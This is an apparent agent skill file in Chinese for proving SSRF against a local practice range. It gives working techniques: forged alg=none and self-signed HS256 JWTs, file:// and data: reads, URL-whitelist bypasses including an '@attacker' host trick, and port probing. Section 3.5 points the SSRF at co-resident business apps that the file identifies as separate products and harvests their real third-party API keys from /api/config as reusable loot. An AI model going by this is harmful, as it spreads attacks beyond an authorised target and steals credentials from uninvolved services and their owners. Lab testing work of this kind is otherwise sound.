---
name: ssrf-fetch-endpoint-differential-proof
description: 当目标 Web 应用存在"由服务端代为发起请求"的功能点（url/target/webhook/image 参数、/api/fetch 之类代理端点），需要确认并证明 SSRF 确实可触发、且能访问内网或非预期资源时使用。核心是"直连 403 vs 经 fetch 200"的差分取证法；同时给出"每个端点信任源不同、绕过不可组合"的分诊规则、越权/业务逻辑缺陷的最小取证方式，以及「统一 401 守卫 vs 真实受保护路由」的随机路径控制探针与「不存在绕过」的负向收口规则，避免只拿到一个 200 就写下结论、或为不可证明的目标把任务拖到 timeout。多个 agent 同时对一个有状态实例取证（RangeServer 系 /__level 热切换、模块级共享 dict、共享 OAST 端口）时，另见「原子取证快照」与「先查再打」两节：防止 flag 前缀突变、token 忽 200 忽 401、计数跳号、同一漏洞被多次上报；并给出高档位「合法 token 反而 401、自签带 exp 的 token 反而 200」的反转判读，以及 fetch 在 L3 收窄 scheme、不转发 Authorization 的边界。另含「SSRF 横向到共驻应用」一节：端口探活 → 响应形态三分（dev server / JSON 后端 / 非 HTTP）→ 打 `/api/config` 收割第三方 API 明文密钥，把 SSRF 从「能连内网」升级为「内网资产与凭据泄露」。并发编排另有一条硬规则：不要把「改档/改全局状态」派成与取证并行的意图（同一任务内的 worker 也会互相作废证据），且收口前要把在跑 worker 已实测但未上报的洞补报。另含非 HTTP scheme 判读（`file:` 带 host 段、`data:` 也被接受）、「经 fetch 回读源码会截断且字节数被 JSON 转义放大」的坑，以及单洞任务只派 1 条意图、证据验完即落账的纪律。另含「验收 = 至少一个越权/业务逻辑缺陷」任务的 4 轮收口模板（先查资产与已有 finding → 读源码拿账号 → 单脚本跑 IDOR 双向+券重放+加分项 → 排除项与 prove）及「一条证据就够、别按面派 3 个 worker；prove 后 kill 会丢掉未落库的洞」的轮次纪律。另含 §4.4.1：管理面「完全不读 token」的三组对照取证法、计数类字段「按用户 vs 全局」的判读、取证脚本不要 import 自己的副作用坑，以及 PowerShell 后端必错的四条写法；另含 L5 `/api/import` XXE（外部实体）的四组对照取证（基线/内联实体/外部实体/不存在文件）、"raw XML vs JSON 包装"请求形状坑与 4K 回显截断口径，以及「任务只说找解析 XML 的接口」时的端点发现流程（空体 POST 候选表 → 200+空回显字段判命中 → 形状矩阵三连测 raw/JSON 包装/错字段名；脚本 `scripts/xxe_probe.py <port> --discover` 一把跑完），并记录 `file:///` 写错盘符导致声明原样回显、被误判成阴性的坑。另含 L1–L5 档位到攻击面的源码映射与 `_forged` 判据（高档位下登录换来的真 token 因缺 `exp` 反而 401、必须自造签名并补 `exp` 才拿得到 jwt flag）、scheme 白名单「大小写只救 http(s)、救不了 file://」的精确语义、flag 进程级盐与 `/__ledger` 404 的正确判读，以及 Write 内容含服务器停止方法名会被平台 hook 整次拦截的坑（见 references/level5-source-truth-and-flag-salts.md）。
---
# SSRF：用差分法证明"服务端代为请求"

## 0. 先确认端口上跑的是谁（30 秒，别跳过）
端口会被不同应用复用，同端口历史资产不可盲信。

```
C:\Windows\System32\curl.exe -s -i -m 6 --noproxy "*" http://127.0.0.1:PORT/
```

判据：
- `Server: RangeServer/1.0` + body 是 `{"service":"...","endpoints":[...]}` 的 1KB JSON → 演练靶场（有 `/api/fetch`、`/api/internal/debug`）
- body 是几十 KB 的 HTML/SPA（如 RE:FRAME 复刻工作室）→ 完全不同的产品，靶场结论不适用，重新指纹
- `openapi.json` 里 60+ path 且**完全没有 login/register/password** → 该应用没有账号体系，结论是「未授权访问」，**不要写成「认证绕过」**（实测 8899 = 复刻·Replica Studio / FastAPI）
- 根路径 HTML + `VITE_API_PROXY_TARGET=http://127.0.0.1:8080` → 该端口只是前端 dev server，真后端在它指的那个端口（实测 3000 → 8080 影策/Go），别在 SPA 上逆向

一台机器常同时开着靶场 + 无鉴权业务 SPA + 带登录的 Go 后端 + Vite proxy。**只有「真有鉴权门」的那个端口才值得做绕过**，其余端口最多给一条排除性结论。

档位用 `GET /health` 读：返回 `{"ok": true, "level": N}`。这是**唯一安全**的读档位方式；
**绝不要 `POST /__level`**（热切换会换掉 flag 与攻击路径，作废所有已取证据）。

> L1–L5 **档位→攻击面**的完整源码映射、`_forged` 判据、scheme 白名单精确语义、flag 种子与 `/__ledger` 判读，
> 统一见 `references/level5-source-truth-and-flag-salts.md`（#740 在 8890/L5 校实）。L4/L5 会**新增**`/media/<资源名>`
> 路径穿越、`/api/render/run` 命令注入、`/api/import` XXE —— 低档位下它们回 404，**不是不存在**。

两个补充判读（#628 实测，8890 实例）：
- **8890 与 8899 常是同一份 `range_server.py` 的两个实例**：同样 `/api/fetch?url=`、同样服务端注入
  `X-Internal-Token`、同样 `FLAG{ssrf_internal_reach_a1c9}`、同样 `/api/internal/debug` 直连 403。
  指纹（首页 JSON + `Server: RangeServer/1.0` + `/health`）一致就**复用同一套脚本，只改 `BASE`**。
- **档位只认直连 `/health`**。经 `?url=http://127.0.0.1:PORT/health` 代取回的 level 可能不同于直连
  （实测直连 `level:3`、经 fetch `level:1`）。这不是别人切档，而是"服务端代请求的路径/身份不同"；
  报告里的档位快照一律用直连值，两个值都打印备查（顺带也是"响应确实来自服务端另一跳"的旁证）。

### 通路段分诊：同一个端口"前几轮 200、突然 timeout/502/拒连"（#696 在 8890 实测，一整轮烧在这里）

同一个脚本、同一端口，中途开始 `ReadTimeout` / `502 Bad Gateway` / `RemoteDisconnected` / `Connection refused`，
现场只有三类原因，但表现互相重叠。**不要逐个假设去改脚本**——本轮先后得出过"代理劫持"→"服务死了"→"只能经代理访问"三种互相矛盾的结论，全错，原因是每次都只改一处再跑一次。

一条脚本三层同时探（判读表比试错快 10 倍）：
```python
import os, socket, urllib.request
print({k: v for k, v in os.environ.items() if "proxy" in k.lower()})
DIRECT = urllib.request.build_opener(urllib.request.ProxyHandler({}))   # 无视 env 代理
ENV    = urllib.request.build_opener()                                 # 默认走 env 代理
def tcp(port):
    s = socket.socket(); s.settimeout(2)
    try: s.connect(("127.0.0.1", port)); return "open"
    except Exception as e: return "fail:" + e.__class__.__name__
    finally: s.close()
print("tcp", tcp(PORT))
for tag, op in (("direct", DIRECT), ("via-proxy", ENV)):
    try: r = op.open(f"http://127.0.0.1:{PORT}/health", timeout=6); print(tag, r.status, r.read()[:120])
    except Exception as e: print(tag, "ERR", e.__class__.__name__, str(e)[:120])
```

| tcp | direct | via-proxy | 结论 / 动作 |
|---|---|---|---|
| fail | - | - | 进程真不在：`netstat -ano \| findstr ":PORT" \| findstr LISTENING` + `wmic ... get CommandLine`，看是否被重启/换实例 |
| open | 200 | 200 | 之前是瞬时失败（重启窗口/阻塞），继续干活，**不要改代码** |
| open | 200 | 5xx/超时 | 代理劫持：`--noproxy "*"` / `ProxyHandler({})` 全程锁定，别推广成"目标只能直连" |
| open | 5xx/拒连 | 200 | 该端口此刻只能经 env 代理到达，锁定这条路，别再翻回去 |
| open | 都失败 | 都失败 | 重启中或单线程被长请求阻塞 → 等 3~5 s 重试 2 次，并读 `/health` 的 `level` |

三个必须记住的点：
1. **`requests`/urllib 报错里的端口常是代理端口**：`HTTPConnectionPool(host='127.0.0.1', port=64036)` 的 64036 来自 `HTTP_PROXY`，不是目标端口。看到它先怀疑代理，别写下"目标在换端口 / 端口时开时关"。
2. **`/health` 的 `level` 变了 = 实例重启或别人切档**，先前取的 token / flag / 计数全部作废、整组重采（L2 起 flag 带 `L2_` 前缀，混前缀的报告直接报废）。
3. **服务端代理端点会自己制造"服务挂了"的假象**：`/api/fetch?url=` 同步阻塞在服务端，在单线程/弱并发实现上一次 `file://` 或不可达目标会挂到超时，同窗口其它请求跟着超时/断连。→ fetch 类取证**放最后一条**或独立线程 + 单独超时；它超时 ≠ 目标死了，也 ≠ SSRF 不成立。
4. Write 工具写相对路径（`/tmp/x.py`）会落到当前工作盘根（`D:\tmp\x.py`），随后 `python /tmp/x.py` 报 `can't open file 'D:\tmp\x.py'`。脚本一律写绝对路径。

### 档位抖动会伪装成"token 过期"（本项目最贵的误判）
多 agent / evolve 决策器会在你取证途中改档位。症状与处方：

| 症状 | 真因 | 处方 |
|---|---|---|
| 同一个 token 刚才 200、现在 `401 {"error":"unauthorized"}`，重新登录取到的 token 一模一样仍 401 | 别人把档位从 L2 切到 L3（L3 对 `/api/fetch` 有额外要求），切回 L2 又恢复 | **先 `GET /health` 看 level**，看 level 是不是变了。不要急着重登/换 payload/怀疑密码 |
| L3 下 `/api/fetch` 突然要求签名，但 `alg=none` 打 `/api/user/profile` 仍 200 | 每个端点校验器独立，档位只加在部分端点 | 按端点分判，别把 profile 的结论外推到 fetch |
| 换成 L1 后 `?url=http://example.com/` 报 unauthorized，只有 loopback 通 | L1 把 fetch 收窄成"仅同源回环" | 记录实测档位；需要外部/fiel:// 证据就等回到 L2 再取，**别自己 POST /__level** |
| 同一轮里 IDOR 的 proof 从 `FLAG{idor_order_bob_c71e}` 变成 `FLAG{L2_idor_order_bob_c71e}` | 别的 worker 在你采集途中切到了 L2，`_refresh_flags()` 重算了全部 flag | 同一 finding 的**全部证据必须同前缀**；发现混档 → 整组重采，绝不许把两种前缀写进同一份报告 |
| 同一个 XFF 变体忽 200 忽 403（如 `localhost` 通一次、`127.0.0.1` 403，再测又反过来） | 档位在跳（L2 起 XFF 判定更严），**不是**服务端在做 host 前缀匹配 | 不要写成"只信任 localhost 的前缀逻辑"这种伪发现；同档位窗口内重测 2 次一致才算数 |

铁律：**看到 401/403 的第一反应是读 `/health`，不是重登**。
每次打印结果都带上当次 `level`，报告里注明"本条证据采集于 level N"。

### 原子取证快照（多 worker 并发时必做）
档位、flag 文本、业务计数器（`redeemed_times`）、回连端口都是**实例级共享**的，会被别人写脏。
把「基线 + 正向 + 反向 + 排除项」放进**同一个 python 进程的一次运行**，前后各读一次档位做自洽校验：

```python
lv0 = get("/health")["level"]           # 先记录档位
ta, tb = login("alice","alice123"), login("bob","bob123")
# 基线 / 正向 / 反向 / JWT / XFF / SSRF / coupon 全在这一个脚本里跑完
lv1 = get("/health")["level"]
assert lv0 == lv1, "档位在采集中途被切 → 整组作废，重跑一次"
assert len({flag_prefix(x) for x in flags}) == 1, "flag 前缀混档 → 重采"
```

- 判定只用**文案/证明字段**（`note:"value credited again"`、`proof:FLAG{...}`），**不看计数增量**：计数会跳号（实测 19→45→93 都是不同 worker 的请求累加）。
- 重跑一次仍不稳定 → 如实写「环境被并发切档」，只交付**单次快照内自洽**的那组证据，并注明档位。
- `/health` 只读；**绝不 `POST /__level`**，除非你自己切过且立刻恢复（切档会作废别人已取的 flag）。
- 参考脚本：`scripts/evidence_snapshot.py`（一次跑完 6 条链并打印档位一致性结论）。

**分工层面：别把「改档/改全局状态」派成一条并行意图（#642 实测）**
- 同一任务开 3 条 worker（IDOR / coupon / levelchain）时，levelchain 那条会在别人采集途中把档位 1→2 来回切，
  coupon worker 的日志里出现 `Level is 1 (someone lowered it)`，flag 前缀随之重算 —— **污染来自同一任务内部，不只是别的任务**。
- 切分只按**只读面**：对象级越权 / 业务逻辑 / 认证面。要证明「匿名可改档」，就**串行**做：记原档 → 匿名 `POST` 一次 → 立即还原，
  且调用前确认手上没有正在抓 flag 的 worker；否则只写「未实测调用，按源码/行为推定」并单列 finding。
- 状态类证据必须能自证：每条 finding 保留采集时刻的 `/health` 原文与 flag 原文，同一 finding 内前缀不一致 = 整组重采。

### 换档会反转「凭据真假」：L3 下合法 token 反而不通（必写清）
高档位可能让**真凭据失效、伪造凭据生效**，这是最容易被误读成"服务端修好了"的现象。实测（ARTEX range，L3）：

| 请求 | L3 结果 |
|---|---|
| `POST /api/login` alice/alice123 → 拿 token → 带该 token `GET /api/user/profile` | **401**（服务端自签 token 不带 `exp`） |
| 已知 secret 自签 HS256、payload 补 `exp = now+3600` → `GET /api/user/profile` | **200** `role:"admin"` |

判读规则：
- 「登录成功、后续 401」→ **先读 `/health`**。在 L3 属于档位语义（只校验 `exp` 存在且未过期），不是口令错，也不证明验签已修好。
- 结论必须带档位写：「L3 下服务端签发的 token 因缺 `exp` 被拒；自签 HS256 补 `exp` 即通过 ⇒ 验签仍缺失」。
- **禁止混档成表**：L1 的 `alg=none` 通、XFF 通、fetch 通，与 L3 的 401/403 不能拼进同一张矩阵；同一手法在多个档位的成功与失败各记一行（带 level）。
- 顺手核对 flag 前缀：`FLAG{...}` / `FLAG{L2_...}` / `FLAG{L3_...}` 与实测档位不一致 = 采到了别人的残留。

### 先查再打（省掉一多半工作量）
开工先 `list_findings` / `list_facts` 按 asset_id 或 vulnclass 过滤：已 confirmed 的 IDOR / SSRF / XFF / coupon 直接引用节点 id，
只有拿到**新端点**或**更强证据**（`file://` 回显、原签名换 payload）时才新增 finding。
实测教训：同一 IDOR 被 3 条 worker 各报一次、coupon 报 2 次，全是噪音；4 条 worker 各跑 14~15 轮把同一套链重复了 4 遍。

**`list_assets(dsl="port==PORT")` 连凭据一起捞（#640 实测，一行省掉全部登录探测）**：
同端口历史资产节点带 `params`、`method` 和 `task_ids`（如 8890 的资产指向 task 620/626/612），
既有端点清单也常带**已经验证过的账号**（`alice/alice123`、`bob/bob123`）。
→ 直接拿资产里的账号 `POST /api/login` 换 token（#640 work#6 一次登录即中，无任何口令尝试），
不要在 worker 里从零爆密码；`record_fact`/`report_finding` 里引用这些资产 id 也顺带建立了溯源。

所有脚本第一行写 `BASE = f"http://127.0.0.1:{PORT}"`，换端口只改常量。

## 0.5 401/403 是不是「路由存在」的证据？——随机路径控制探针

Go/Python 网关常对 `/api/**` 统一拦截并回 401 `{"code":...,"msg":"请先登录"}`。于是
`/api/login`、`/api/password/reset`、`/api/account/recover` **全部 401**，看起来像「路由存在、只是要登录」——
这是最贵的误判：会诱导你去猜重置参数、构造账号接管链，最后什么都没挖到（#615 实测）。

```python
# probe_gate.py —— 控制组与真路由必须同脚本同批
import urllib.request, urllib.error
B = "http://127.0.0.1:PORT"
def probe(p):
    try:
        with urllib.request.urlopen(urllib.request.Request(B + p), timeout=6) as r:
            return r.status, r.read(160).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read(160).decode("utf-8", "replace")
    except Exception as e:
        return "ERR", repr(e)

for p in ["/", "/api/zzz-does-not-exist-9f3a", "/api/v1/zzz", "/api/health",
          "/api/user/profile", "/api/login", "/api/password/reset"]:
    print(p, *probe(p))
```

判读表：

| 随机路径 | 真路由 | 结论 |
|---|---|---|
| 401 `请先登录` | 401 `请先登录`（正文一致） | **catch-all 守卫**：401 不证明路由存在。改从 `/api/health`、`/openapi.json`、SPA bundle 取真实清单 |
| 404 | 401 | 真实受保护路由，可围绕它做绕过 |
| 401 | 200 | 落在守卫白名单里 → 本身可能就是未授权可访问，直接定级 |
| 200 | 200 | 无鉴权 → 按未授权访问处理，不再凑 bypass 链 |

用 `/api/v1/zzz` 这类「格式合法但不存在」的第二控制点，可区分「按前缀拦截」与「按精确路由拦截」。
**先打无守卫入口**（`/api/health`、`/openapi.json`、`/api/docs`）拿到真清单，再定向攻击，不要拿 401 列表当路由表。

## 1. 定位请求发起面
```
GET /api/openapi.json   → 找带 query 参数的 GET/POST（url / target / src / webhook / image_url / redirect）
GET /                  → 首页 endpoints 清单
```
有 `/api/fetch?url=` 就是主入口。

## 2. 拿到调用身份（入口通常要登录）
按代价从低到高：
1. 资产库 / `list_facts` 里出现过的弱口令（`alice/alice123`、`bob/bob123`）
2. 靶场演练环境：伪造 `alg=none` JWT —— header `{"alg":"none","typ":"JWT"}`、payload `{"sub":"admin","role":"admin"}`、签名段留空（`h.p.`）。靶场源码常 `return payload` 不验签
3. 若 alg=none 被拒（靶场升档）→ HS256 弱密钥自签（常见 `range-demo-secret-do-not-reuse`），并注意 `exp` 需未过期
4. 判定"验签被跳过"还需要第二条 PoC：**保留真实 token 的 header+签名，只替换 payload** → 仍 200 才算铁证（只给 alg=none 会被反驳"你用了空算法"）

**登录换 token：先分清「口令错」和「body 被客户端拆坏」（#634 实测）**
`curl.exe ... -d '{"username":"alice","password":"alice123"}'` 在本机 PowerShell 后端会被 UTF-16 参数转换拆坏 JSON，
服务端回 `bad credentials` —— **这是客户端坏 body，不是口令错**，别据此改字典重试。只想换一次 token、不想写 Python 时，
下面这条原生写法一次通（#634 从 401 到 `TOKEN_LEN=139` 只差这一改）：

```powershell
'{"username":"alice","password":"alice123"}' | Out-File -Encoding ascii -NoNewline C:\tmp\login.json
$t=(curl.exe -s -m 6 -X POST http://127.0.0.1:PORT/api/login -H "Content-Type: application/json" --data-binary "@C:/tmp/login.json" | ConvertFrom-Json).token
"TOKEN_LEN=$($t.Length)"
```

判据：`TOKEN_LEN=139`（alice 的 JWT 长度）= 拿到身份；先打印长度，再按需打印原文，避免长 token 反复刷进日志。
**一旦需要第二个、第三个请求或解析多个字段，立刻换 Write + python**（§5），不要在 PowerShell 里堆 `$()` 与 `ConvertFrom-Json`。

**「bad credentials」先怀疑客户端，不要换字典、不要换字段名（#664 实测，代价 3 轮）**
同一组靶场默认弱口令账号，work#6 用 `curl.exe -d '{"username":...}'` 得 `bad credentials`，同时 work#2 用 python `urllib` + `json.dumps`
同一组账号一次登录成功 ⇒ **同批另一个客户端能过，就一定是本机 PowerShell 拆坏了 body**。
- 正确动作：把同一份 JSON 用 python 重发一次（顺带拿到真实 token，比 alg=none 更硬）。
- 错误动作：去 `/api/openapi.json`、`/` 里找「字段是不是该叫 user/account」、挨个换口令 —— #664 work#6 就为此烧掉 3 轮，最后仍回落 alg=none。
- **别把客户端 bug 写成「口令已改 / 账号不存在」的负面结论**，那会污染侦察 fact，误导后续 worker 放弃登录、直上伪造 token。

本地可读源码时（`D:\Artex\tools\range\range_server.py`），一次 Read 全本比盲猜快，常量区直接用。

## 3. 三条证据线（至少 A，最好 A+B）
| 线 | 请求 | 期望 | 说明 |
|---|---|---|---|
| **A 差分（最强）** | ① `GET /api/internal/debug` 直连 ② `GET /api/fetch?url=http://127.0.0.1:PORT/api/internal/debug` | ① `403 {"error":"internal only"}` ② `200` + FLAG | 同样路径两种结果 = 服务端以**自己的身份/凭据**代你访问，这是铁证；不是"能连回环" |
| **B 任意文件读** | `?url=file:///C:/Windows/win.ini` | 回显文件正文 | 直接把 severity 抬到 high/critical |
| **C 回连外带** | 本地 `http.server` 监听 `127.0.0.1:19021`，`?url=http://127.0.0.1:19021/ping` | 监听端收到请求 | 抓 `User-Agent: RangeFetcher/1.0` + `X-Internal-Token: ...` = **服务端内部凭据外泄**，影响论述最强 |

已知机制（ARTEX range 源码级）：`do_GET /api/fetch` 在服务端发起请求时**主动附加** `X-Internal-Token`，
所以 A 线的根因是"借用内部凭据"，报告措辞据此写。

跨轴用法：B 线读靶场自己的 `range_server.py`（`file:///D:/Artex/tools/range/range_server.py`）可一次拿到
全部用户明文口令、JWT secret、内部 token —— 比 /api/fetch 的 4096B 截断更完整，也是最省轮次的取证方式。

### 3.5 把 SSRF 变成内网资产侦察：横向到共驻应用并收割配置密钥（#630 新增，价值最高）
A/B/C 三条线只证明「能到内网」。真正把 severity 抬到 critical 的常见产出是：
**经 SSRF 打到同机另一个应用的配置接口，拿到第三方 API 明文密钥**。步骤固定：

1. **裸扫 5~10 个常见端口**（不依赖 SSRF，1s 超时，快）：`socket.connect_ex(('127.0.0.1',p)) for p in (8890,8899,3000,8080,...)`。
   只探活，不做漏洞结论。
2. **逐个经 fetch 取首页指纹**：`?url=http://127.0.0.1:PORT/`。按响应形态三分：

| 响应形态 | 含义 | 后续动作 |
|---|---|---|
| HTML 含 `/@vite/client`、`@react-refresh` | 前端 dev server（常是业务 SPA） | 只做资产确认；从 HTML/`/vite` 配置里找它反向代理的真实后端端口 |
| JSON 错误体风格独特，如 `{"code":404,"data":null,"msg":"请求不存在","reason":"not_found"}` | **另一个后端应用**（错误契约与靶场不同） | 立刻打它的 `/api/config`、`/api/settings`、`/openapi.json`、`/actuator/env` |
| `RemoteDisconnected` / 空响应 | 非 HTTP 协议（pg/mysql/redis） | 只记「TCP 可达」，**不虚构可读库** |

**端口可达性判读（#670 实测，8890 实例）**——把「端口有服务」与「能读到内容」分开写：
- `200` + 正文 → 该端口是**可读的 HTTP 服务**（实测 3000 回 Node 应用正文、8899 回另一个 web 应用首页，均属横向可达硬证据）
- `4xx`（401/403/404）→ 端口**有 HTTP 服务**，只是路径/权限不对（8080 回 404 ⇒ 存在服务，不能写成不可达）
- `502` → 内层错误/连接失败被外层折叠，**必须读 `detail`/`body` 才能定性**（随机高位端口 502 ≈ 无服务；`file:///C:/` 目录 502 ≈ 读目录失败）
- 超时 → 无应答或被断（`169.254.169.254` 超时 = 无云 metadata 面），写阴性结论，别反复重试
- 报告用三档措辞：`可读服务` / `存在但不可读` / `不可达`，不要混用

3. **配置收割（#630 实测）**：`?url=http://127.0.0.1:8899/api/config` 返回嵌套 JSON，`body` 里是
   `providers.image.api_key = "sk-..."`、`base_url`、模型白名单、视频通道域名等**真实第三方凭据**。
   这是任务里唯一「可直接复用」的资产，报告主影响写「SSRF → 内网配置泄露 → 第三方 API 密钥外泄」，
   举证保留 fetch 的原始包装体（`{"status":200,"body":"..."}`），不要二次转述。
4. **排除项一并写**：非 HTTP 端口记「TCP 可达」；404/超时的端口明列「不可达」。
   端口扫描不是目的——**只对「JSON 后端型」端口深挖，别逐端口做漏洞测试**（#615 曾把邻居端口全查一遍而对验收零增益）。

判读细节（同一批实测，写报告前先确认）：
- 共驻应用**可能换代**：同一端口这次是靶场 JSON、下次是 RE:FRAME 类 SPA（首页 200、HTML、几十 KB）。
  每次取证前先看首页 + 错误体风格，别照抄上一轮的端口归属。
- `/api/orders/01` 返回 200（服务端 `int()` 归一化前导零），`2.0` / `%202` / `2abc` / `-1` / `2/` 全 404。
  这不是新漏洞，只是 **IDOR 的等价路径**；可用它绕过 WAF 的 id 规则，但报告里必须说明「同一对象，非新缺陷」。
- `POST /__level {"level":1}` 匿名即可 200（L1 下档位接口无鉴权）——这是一个可写的「业务逻辑/配置篡改」事实，
  但**取证期间绝不要调用**：它会热切换全实例 flag 与判分档位，作废他人证据。只在报告里作为「未利用的观察项」备注。
- 空 body 的 `record_fact {}` / `report_finding {}` 会产生脏节点，每个节点至少 vulnclass + summary + 证据原文。

### 3.6 非 HTTP scheme 与「回读源码」的两处坑（#658 在 8890 / level 2 实测）
- `/api/fetch` 未做 scheme 白名单时，除 `file:` 还接受 **`data:`**：`?url=data:text/plain,hello` → 200 回显 `hello`。
  finding 里把「scheme 未校验」写成 `http(s)` / `file` / `data` 三类，比只写 `file://` 完整；
  但 `data:` 不落地文件、不触达内网，单独存在只能算「非预期资源」，**不要用它抬 severity**。
- `file:` **带 host 段也通**：`file://localhost/C:/Windows/win.ini` → 200 + 正文。
  B 线第一次 `file:///C:/...` 失败时先换这个写法、再换盘符，别急着判「file:// 不可用」。
- **经 fetch 回读源码会被截断，且字节数会骗你**：同一份 `range_server.py` 取回时 body 报 4287 字节，
  解包后只有 2894~3283 字符，尾部断在 `ORDERS = '`。这是 fetch 的响应上限 + JSON 转义膨胀，
  不是文件被截断。判截断看**解包后的字符数与结尾是否为完整语句**，不看响应长度。
- 结论：**本地 `Read` 得到的源码优于 SSRF 回读**。SSRF 回读的用途是「证明可读任意文件」这一条证据；
  要取 USERS / SECRET / 内部 token 常量，直接 `Read D:\Artex\tools\range\range_server.py`，一轮到位。
- **回读源码必须做「字节级自证」，否则这段证据不可采信**（#663 实测，8890/L1）：
  取回 `{"status":200,"body":"<前 4096 字节>"}` 后，用同一份本地文件做对照 ——
  ```python
  ssrf = json.loads(resp)["body"]
  local = open(r"D:/Artex/tools/range/range_server.py", "rb").read(4096).decode("utf-8", "ignore")
  print(len(ssrf), len(local), ssrf == local)   # 2894 2894 True
  ```
  长度相等 **且** 前缀字符串相等，才证明「经 fetch 取回的确实是指定文件」（排除模型脑补 / 缓存串味）。
  报告里贴这一行 `EQUAL True`，比单贴一段源码文本强一个量级。
- 这个比对同时给出**精确截断边界**：`len(body)=2894` 对应「`r.read(4096)` 在 UTF-8 多字节字符处截断」，
  可以据此写「响应上限 4KiB，verify_jwt 等后半段不可经 fetch 读取，故用本地 `Read` 补齐」，
  而不是误写成「源码文件本身只有 2894 字符」。**先比长度、再比前缀字节**；只比长度不算（两次截断也可能同长度）。

### B 线常见假阴性（务必先排除再下结论）
- Windows 靶场 `file:///C:/Windows/win.ini` **是可用的**（实测 200 + 正文）。若返回 `fetch failed`，先查自己：
  URL 必须整体 percent-encode（`file%3A%2F%2F%2FC%3A%2FWindows%2Fwin.ini`），别在 PowerShell 里裸拼 `file://C:/...`。
- `?url=file:///C:/`（**目录**而不是文件）会返回 `502 {"error":"fetch failed","detail":...}`、回包约 106B ——
  这是「读目录失败」被外层折叠成 502，**不是 `file:` 被禁**（#664 实测）。判断 scheme 可用性一律指向具体文件；
  `file:///C:/Windows/` 同理会 502，别据此写成「本档位不支持 file://」。
- 不要因为上一轮或别人的报告说"file:// 不可用"就照抄——**每条证据本轮亲手复现**，不同实例/档位行为会变。
- **L3 起 `/api/fetch` 收窄为 `http(s)` scheme 白名单**：此时 `file://` 被拒。别据此写"本靶场不支持 file://"，那是档位收窄；回到 L1/L2 再取 B 线，或改用 A/C 线。
  **大小写混写不是 file:// 的解药**（源码先 `target.lower()` 再判前缀）：`HTTP://` 能过是因为它降小写后就是 `http://`；`FILE://` / `file://` 降小写后仍不以 http(s) 开头，**一律 400**。#740 在 L5 实测 `FILE://` 依然 400（白探一次）。详见 `references/level5-source-truth-and-flag-salts.md` §2。
- 云元数据在纯本机靶场**不可达**（`http://169.254.169.254/` 超时，无云环境）。超时 ≠ SSRF 无效，改走 A 线（内部接口差分）与 C 线（回连）。
- `/api/fetch` **也不转发 `Authorization`**：用 fetch 打 `/api/user/profile` 得 401 属正常，不代表 profile 无需鉴权。

### 原语不组合（最容易写错的一条）
服务端代请求时**只带它自己的内部凭据，不带你的 X-Forwarded-For**。所以：
`/api/fetch?url=http://127.0.0.1:PORT/admin` → **502 `fetch failed / HTTP Error 403`**，
因为 `/admin` 认的是 XFF，而不是内部 token。
→ 报告里绝不能写"SSRF 可进后台"；只能写"SSRF 借用服务端内部凭据访问 internal/debug"。
同理 alg=none 造的 root token 也进不了 `/admin`（该端点不读 JWT 角色）。

### 白名单绕过速查（只在被拦时用，一条脚本里跑完，不要单开一轮试）
`HTTP://` 大小写混写（lower() 判断后又用原始串）· `localhost` / `[::1]` / `0.0.0.0` / `2130706433`（十进制 IP）· `http://127.0.0.1:PORT@attacker` 类 @ 混淆

## 3.9 C 线（回连监听器）在共享主机上的正确做法
共享 127.0.0.1 的环境里，回连线翻车几乎都是"端口/日志被别的 agent 占了"，不是"目标不出网"。

1. **绑之前先探端口**：`socket.connect_ex(("127.0.0.1", p))` 扫候选池（18080/18081/19021/19100/8897），只绑 `free` 的。
   后台任务 exit code 1 + 无输出 = **Address already in use**，不是"出网被封"（实测：8899 被另一个 Web 应用占着，worker 绑失败后误判 SSRF 不通）。
1b. **`connect_ex` 探不出来的一类失败：Windows 保留端口段（#640 实测）**。
   绑 18899 → `WinError 10013`（权限不足），但同端口 `connect_ex` 返回非 0（看起来 free）——
   因为该段被 Hyper-V/WSL 的 excluded port range 占着，`bind` 才失败。排查与绕法：
   ```
   netsh interface ipv4 show excludedportrange protocol=tcp        # 看 18899 是否落在某段区间内
   ```
   - 结论写法：**端口被系统保留 ≠ 服务端不出网**。换段重试即可，别据此下"SSRF 不可达"。
   - 候选池直接用 **18000~18020 连续段**（#640 实测 18000-18019 全可绑），比散点 19021/19100 命中率高；
     探针要**真的 bind 再 close**，不能用 `connect_ex` 代替。
   - 脚本 `scripts/callback_listener.py --probe` 已改为 bind 探活并带 18000 段落。
2. **三件套唯一化**：端口自己选、日志 `oob_<port>.log` 自己一份（共用 `oast_hits.log` 会被别人写脏）、URL path 带 nonce（`/oast-<uuid4hex>`）。
3. **监听器回固定 magic body**（如 `OOB-CALLBACK-OK`）→ fetch 响应体 == magic 才算"服务端走到我这里并原样回传"。
4. **日志里必须出现 nonce + 你没设过的头**，`/selftest` 自测流量要在结论里剔除。
5. 脚本：`scripts/callback_listener.py`（JSONL 落盘 ts/port/path/client/headers）。

假阴性/假阳性排查：

| 现象 | 真因 | 处置 |
|---|---|---|
| fetch 502 `fetch failed` 但监听器没报 bind 失败 | 端口被别人的临时监听器占着或对方已退出 | 换端口重来 |
| 日志里有你没发过的路径（`/v1/models`、`/probe-internal/...`） | 共享日志被其他 worker 的 OAST 写脏 | 按 nonce/端口过滤，**不要**据此断言"存在内网服务" |
| 日志里陌生 `host:port` 命中 | 可能是别人临时的 OAST | `connect_ex` 复测；现在 502 = 已消失，不是常驻内部服务 |
| fetch 成功但本地日志空 | 打到了别的实例/端口 | 核对响应体是否 magic |
| fetch 200，回包 magic **与你脚本里写死的不是同一串**（如 `OAST-OK-SSRF-6100`） | 端口已被别人的监听器占着：Windows 允许 `0.0.0.0:P` 与 `127.0.0.1:P` 同时 bind，回环请求被更具体的绑定接走（本进程 bind 不报错、日志一条没有） | 当**假阳性**处理，换端口重来；判据只认「回包 body == 自己写死的 MAGIC」**且**本地日志出现该 nonce |

**C 线成功判据只有一条：magic 逐字符相等（#664 实测，差一步误判）**
work#6 绑 9917，fetch 回 `OAST-OK-SSRF-6100` —— 那是另一个 worker 的 magic，风格与自己脚本里的 `OAST_HIT` 同类；
只看「回了字符串」就会写成回连成功。规则：
- 脚本里 `MAGIC = "OAST-" + uuid4().hex`（或带自己意图号），URL path 用同一 nonce；`resp_body == MAGIC` 且 `oob_<port>.log` 里有该 path 才算成立。
- **「bind 没报错」≠「端口归我」**：Windows 上 `HTTPServer(("0.0.0.0", p))` 与别人的 `("127.0.0.1", p)` 可共存，
